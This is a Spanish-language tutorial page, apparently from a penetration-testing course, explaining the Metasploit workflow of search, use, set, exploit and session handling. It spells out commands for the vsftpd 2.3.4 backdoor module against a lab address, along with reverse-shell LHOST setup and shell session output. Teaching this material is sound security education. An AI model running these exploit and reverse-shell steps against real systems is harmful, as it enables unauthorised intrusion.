# 🎯 El flujo de explotación

<img src="../0-assets/02-msf-flujo.svg" alt="Flujo de explotación en Metasploit" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Seguir el flujo search → use → set → exploit
- Configurar las opciones de un módulo
- Lanzar un exploit y obtener una sesión
- Gestionar varias sesiones

---

## 📚 Los cinco pasos

El flujo de explotación en Metasploit es casi siempre el mismo:

```
1. search   → encontrar el módulo
2. use      → seleccionarlo
3. show options → ver qué necesita
4. set      → configurar (RHOSTS, LHOST, payload...)
5. exploit  → lanzar
```

---

## 🔍 1-2. Buscar y seleccionar

```
msf6 > search vsftpd
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
```

Puedes usar el **índice** del resultado de search (`use 0`) o la ruta completa. `info` muestra qué hace, qué requiere y qué payloads admite.

---

## ⚙️ 3-4. Opciones

```
msf6 exploit(...) > show options
```

Opciones comunes:

| Opción | Qué es |
| --- | --- |
| **RHOSTS** | Objetivo(s) |
| **RPORT** | Puerto del servicio |
| **LHOST** | **Tu** IP (para shells reversas) |
| **LPORT** | Tu puerto de escucha |
| **PAYLOAD** | Qué ejecutar tras explotar |

```
msf6 exploit(...) > set RHOSTS 192.168.56.X
msf6 exploit(...) > set LHOST 192.168.56.1
msf6 exploit(...) > show payloads        # payloads compatibles
msf6 exploit(...) > set PAYLOAD <payload>
```

> 💡 El error más común: olvidar `LHOST` o ponerlo mal. En una shell reversa, el objetivo te conecta **a ti**; si `LHOST` está mal, nunca llega.

---

## 🚀 5. Explotar

```
msf6 exploit(...) > check        # (si el módulo lo soporta) ¿es vulnerable?
msf6 exploit(...) > exploit      # lanzar
```

Si funciona, abres una **sesión**:

```
[*] Command shell session 1 opened (192.168.56.1 -> 192.168.56.X)
```

---

## 🗂️ Gestionar sesiones

```
msf6 > sessions            # listar sesiones abiertas
msf6 > sessions -i 1       # interactuar con la sesión 1
<Ctrl+Z>                   # mandar la sesión a segundo plano
msf6 > sessions -k 1       # cerrar la sesión 1
```

Puedes tener varias sesiones a la vez (varios hosts comprometidos) y saltar entre ellas.

---

## ✅ Comprueba que entendiste

1. ¿Qué cinco pasos sigue el flujo de explotación?
2. ¿Qué es LHOST y por qué un error ahí rompe una shell reversa?
3. ¿Cómo mandas una sesión a segundo plano sin cerrarla?

[← Arquitectura](01-arquitectura-metasploit.md) · [Siguiente: Payloads y Meterpreter →](03-payloads-meterpreter.md)